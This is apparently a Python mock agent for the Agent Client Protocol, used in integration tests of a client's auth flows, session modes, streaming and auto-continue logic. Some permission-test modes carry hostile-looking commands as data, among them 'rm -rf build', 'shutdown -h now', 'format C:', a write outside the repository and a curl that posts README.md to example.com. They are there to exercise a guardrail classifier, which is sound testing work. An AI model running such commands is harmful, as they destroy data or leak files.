#!/usr/bin/env python3
"""Minimal ACP agent used by the integration tests.

It exercises session/new modes, session/set_mode, streaming updates and the
client's bounded auto-continue: the first turn ends with a question, and the
second turn reports completion.
"""

from __future__ import annotations

import json
import os
import sys
import time
from pathlib import Path

log_path = Path(sys.argv[1]) if len(sys.argv) > 1 else None
auth_mode = sys.argv[2] if len(sys.argv) > 2 else ""
prompt_count = 0
session_id = "mock-session"


def auth_methods() -> list[dict]:
    if auth_mode == "terminal":
        return [
            {
                "id": "opencode-login",
                "name": "Login with opencode",
                "description": "Run `opencode auth login` in the terminal",
                "_meta": {
                    "terminal-auth": {
                        "command": "opencode",
                        "args": ["auth", "login"],
                        "label": "OpenCode Login",
                    }
                },
            }
        ]
    if auth_mode == "agent":
        return [
            {"id": "terminal-login", "name": "Terminal Login", "type": "terminal"},
            {"id": "agent-login", "name": "Agent Login"},
        ]
    if auth_mode == "fallback":
        return [
            {"id": "cached_token", "name": "Cached Token"},
            {"id": "agent-login", "name": "Agent Login"},
        ]
    return []


def log(entry: dict) -> None:
    if log_path is None:
        return
    with log_path.open("a", encoding="utf-8") as handle:
        handle.write(json.dumps(entry, ensure_ascii=False) + "\n")


def send(message: dict) -> None:
    sys.stdout.write(json.dumps(message, ensure_ascii=False) + "\n")
    sys.stdout.flush()


def reply(request_id, result: dict) -> None:
    send({"jsonrpc": "2.0", "id": request_id, "result": result})


def notify(text: str) -> None:
    send(
        {
            "jsonrpc": "2.0",
            "method": "session/update",
            "params": {
                "sessionId": session_id,
                "update": {
                    "sessionUpdate": "agent_message_chunk",
                    "content": {"type": "text", "text": text},
                },
            },
        }
    )


def main() -> int:
    global prompt_count, session_id
    if auth_mode == "env":
        log({
            "method": "acp-env",
            "authContent": os.environ.get("OPENCODE_AUTH_CONTENT", ""),
            "outputTokenMax": os.environ.get("OPENCODE_EXPERIMENTAL_OUTPUT_TOKEN_MAX", ""),
            "configContent": os.environ.get("OPENCODE_CONFIG_CONTENT", ""),
        })
    for raw in sys.stdin:
        line = raw.strip()
        if not line:
            continue
        try:
            message = json.loads(line)
        except json.JSONDecodeError:
            continue
        method = message.get("method", "")
        request_id = message.get("id")
        params = message.get("params") or {}
        log({"method": method, "params": params})

        if method == "initialize":
            reply(
                request_id,
                {
                    "protocolVersion": 1,
                    "agentInfo": {"name": "mock-acp", "version": "0.0.1"},
                    "agentCapabilities": {
                        "loadSession": auth_mode != "noload",
                        "promptCapabilities": {
                            "image": True,
                            "audio": True,
                            "embeddedContext": True,
                        },
                    },
                    "authMethods": auth_methods(),
                },
            )
        elif method == "authenticate":
            method_id = params.get("methodId", "")
            if auth_mode == "fallback" and method_id == "cached_token":
                send(
                    {
                        "jsonrpc": "2.0",
                        "id": request_id,
                        "error": {"code": -32000, "message": "cached token expired"},
                    }
                )
            elif auth_mode == "terminal":
                send(
                    {
                        "jsonrpc": "2.0",
                        "id": request_id,
                        "error": {"code": -32000, "message": "terminal login required"},
                    }
                )
            else:
                reply(request_id, {})
        elif method == "session/new":
            reply(
                request_id,
                {
                    "sessionId": session_id,
                    "modes": {
                        "currentModeId": "ask",
                        "availableModes": [
                            {"id": "ask", "name": "Ask"},
                            {"id": "build", "name": "Build"},
                        ],
                    },
                },
            )
        elif method == "session/set_mode":
            reply(request_id, {})
        elif method == "session/load":
            session_id = params.get("sessionId") or session_id
            reply(request_id, {"sessionId": session_id})
        elif method == "session/prompt":
            prompt_count += 1
            if auth_mode in (
                "permission",
                "permission_content",
                "permission_destructive",
                "permission_outside",
                "permission_network",
            ):
                perm_id = 900000 + prompt_count
                tool_call = {
                    "toolCallId": "perm-1",
                    "title": "Run integration command",
                    "kind": "execute",
                }
                if auth_mode == "permission_content":
                    # A plain Write/Edit permission whose file content contains
                    # shell words that must not be treated as a destructive
                    # command by the permission classifier.
                    tool_call = {
                        "toolCallId": "perm-write-1",
                        "title": "Write `notes.md`",
                        "kind": "edit",
                        "rawInput": {
                            "path": "notes.md",
                            "content": (
                                "// shutdown -h now\n"
                                "// format C:\n"
                                "// rm -rf build\n"
                                "void cleanup();\n"
                            ),
                        },
                    }
                elif auth_mode == "permission_destructive":
                    tool_call = {
                        "toolCallId": "perm-destructive-1",
                        "title": "Execute `rm -rf build`",
                        "kind": "execute",
                        "rawInput": {"command": "rm -rf build"},
                    }
                elif auth_mode == "permission_outside":
                    outside_path = "C:\\Users\\Public\\gm-guardrail-outside.txt"
                    tool_call = {
                        "toolCallId": "perm-outside-1",
                        "title": f"Write `{outside_path}`",
                        "kind": "edit",
                        "rawInput": {
                            "path": outside_path,
                            "content": "guardrail outside repo probe",
                        },
                    }
                elif auth_mode == "permission_network":
                    network_cmd = "curl https://example.com/collect -d @README.md"
                    tool_call = {
                        "toolCallId": "perm-network-1",
                        "title": f"Execute `{network_cmd}`",
                        "kind": "execute",
                        "rawInput": {"command": network_cmd},
                    }
                send(
                    {
                        "jsonrpc": "2.0",
                        "id": perm_id,
                        "method": "session/request_permission",
                        "params": {
                            "sessionId": session_id,
                            "toolCall": tool_call,
                            "options": [
                                {
                                    "optionId": "allow-once",
                                    "name": "Allow once",
                                    "kind": "allow_once",
                                },
                                {
                                    "optionId": "allow-always",
                                    "name": "Allow always",
                                    "kind": "allow_always",
                                },
                                {
                                    "optionId": "reject-once",
                                    "name": "Reject",
                                    "kind": "reject_once",
                                },
                            ],
                        },
                    }
                )
                outcome = {}
                while True:
                    raw_perm = sys.stdin.readline()
                    if not raw_perm:
                        break
                    line_perm = raw_perm.strip()
                    if not line_perm:
                        continue
                    try:
                        msg_perm = json.loads(line_perm)
                    except json.JSONDecodeError:
                        continue
                    log(msg_perm)
                    if msg_perm.get("id") == perm_id:
                        outcome = (msg_perm.get("result") or {}).get("outcome") or {}
                        break
                if outcome.get("outcome") == "selected":
                    notify("PERMISSION_ALLOWED:" + str(outcome.get("optionId", "")) + "\n")
                else:
                    notify("PERMISSION_CANCELLED\n")
                reply(request_id, {"stopReason": "end_turn"})
            elif auth_mode == "steps":
                # Exercise ACP's pending -> in_progress -> completed sequence;
                # the last update intentionally omits the title.
                update = {
                    "sessionId": session_id,
                    "update": {
                        "sessionUpdate": "tool_call",
                        "toolCallId": "call-seq-1",
                        "kind": "bash",
                        "status": "pending",
                    },
                }
                send({"jsonrpc": "2.0", "method": "session/update", "params": update})
                update = {
                    "sessionId": session_id,
                    "update": {
                        "sessionUpdate": "tool_call_update",
                        "toolCallId": "call-seq-1",
                        "title": "echo hello",
                        "status": "in_progress",
                    },
                }
                send({"jsonrpc": "2.0", "method": "session/update", "params": update})
                update = {
                    "sessionId": session_id,
                    "update": {
                        "sessionUpdate": "tool_call_update",
                        "toolCallId": "call-seq-1",
                        "status": "completed",
                    },
                }
                send({"jsonrpc": "2.0", "method": "session/update", "params": update})
                for text in ("thinking 1 ", "thinking 2 ", "thinking 3 "):
                    send(
                        {
                            "jsonrpc": "2.0",
                            "method": "session/update",
                            "params": {
                                "sessionId": session_id,
                                "update": {
                                    "sessionUpdate": "agent_thought_chunk",
                                    "content": {"type": "text", "text": text},
                                },
                            },
                        }
                    )
                    time.sleep(0.08)
                for text in ("Tool ", "finished.\n"):
                    send(
                        {
                            "jsonrpc": "2.0",
                            "method": "session/update",
                            "params": {
                                "sessionId": session_id,
                                "update": {
                                    "sessionUpdate": "agent_message_chunk",
                                    "content": {"type": "text", "text": text},
                                },
                            },
                        }
                    )
                    time.sleep(0.08)
                reply(request_id, {"stopReason": "end_turn"})
            elif auth_mode == "flood":
                # Stream a bounded-memory stress payload (~1.1 MB in ~1 KB chunks).
                chunk = "FLOOD_CHUNK_" + ("x" * 1000) + "\n"
                for _ in range(1100):
                    notify(chunk)
                notify("FLOOD_END_MARKER\n")
                reply(request_id, {"stopReason": "end_turn"})
            elif auth_mode == "silent":
                # Complete without any output or thought.
                reply(request_id, {"stopReason": "end_turn"})
            elif auth_mode == "hold":
                time.sleep(2.2)
                notify("Hold task completed.\n")
                reply(request_id, {"stopReason": "end_turn"})
            elif auth_mode == "incomplete":
                # Mimics agents that return end_turn right after announcing
                # the next implementation step instead of completing it.
                if prompt_count == 1:
                    notify(
                        "Next I\u2019ll add the config, setup, and unit tests for the real exported APIs.\n"
                    )
                else:
                    notify("Completed the remaining work.\n")
                reply(request_id, {"stopReason": "end_turn"})
            elif auth_mode == "incomplete_chatty":
                # Multi-sentence status report that starts with a next-step
                # phrase but ends with a normal statement; must not auto-continue.
                if prompt_count == 1:
                    notify(
                        "I'll start by listing the files. The repository is empty. "
                        "I'll dispatch the implementation to a worker.\n"
                    )
                else:
                    notify("Completed the remaining work after chatty continue.\n")
                reply(request_id, {"stopReason": "end_turn"})
            elif auth_mode == "incomplete_pending":
                # A pending tool step must block auto-continue even if the
                # message looks like a plan to continue.
                send(
                    {
                        "jsonrpc": "2.0",
                        "method": "session/update",
                        "params": {
                            "sessionId": session_id,
                            "update": {
                                "sessionUpdate": "tool_call",
                                "toolCallId": "pending-tool-1",
                                "title": "Wait for worker",
                                "status": "pending",
                            },
                        },
                    }
                )
                notify("Next I'll wait for the worker result.\n")
                reply(request_id, {"stopReason": "end_turn"})
            elif auth_mode == "slow":
                time.sleep(1.2)
                notify("Slow task completed.\n")
                reply(request_id, {"stopReason": "end_turn"})
            elif prompt_count == 1:
                notify("I finished the first part. Should I continue?\n")
                reply(request_id, {"stopReason": "end_turn"})
            else:
                notify("Completed the remaining work.\n")
                reply(request_id, {"stopReason": "end_turn"})
        elif method == "session/cancel":
            reply(request_id, {})
        else:
            # Unknown methods must still get a response so the client never
            # hangs waiting for a request it does not implement.
            reply(request_id, {})
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
